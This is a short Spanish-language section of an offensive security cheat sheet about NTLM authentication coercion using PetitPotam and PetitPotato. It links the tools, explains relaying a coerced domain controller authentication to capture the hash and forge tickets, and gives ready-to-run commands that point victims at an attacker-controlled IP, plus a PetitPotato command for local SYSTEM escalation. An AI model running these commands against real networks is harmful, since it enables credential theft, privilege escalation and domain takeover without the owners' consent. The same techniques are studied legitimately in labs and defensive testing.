# PetitPotam / PetitPotato — coerción NTLM

Forzar autenticaciones NTLM con PetitPotam o ganar SYSTEM en local con PetitPotato.

## 8. PetitPotam / PetitPotato (coerción NTLM)

Otra vía para forzar autenticaciones y capturar el hash:

- [PetitPotato](https://github.com/wh0amitz/PetitPotato)
- [PetitPotam](https://github.com/topotam/PetitPotam)

PetitPotam obliga a un equipo a autenticarse (NTLM) contra un servidor que controlamos: es **coerción de autenticación**. Clásico en laboratorios: relayar ese NTLM hacia el DC y quedarse con el hash del máster para forjar tickets.

```
python3 PetitPotam.py <IP_atacante> <IP_objetivo>
```

- `<IP_atacante>` → escuchador NTLM (responder / ntlmrelayx).
- `<IP_objetivo>` → máquina que forzará la autenticación (un DC es lo interesante).
- Requiere una herramienta escuchando para capturar el NTLM; por sí solo no da la contraseña.

PetitPotato combina la coerción con la impersonación de servicio para ganar SYSTEM en local, sin relay:

```
PetitPotato.exe -relayServer <IP_atacante> -l 1678
```
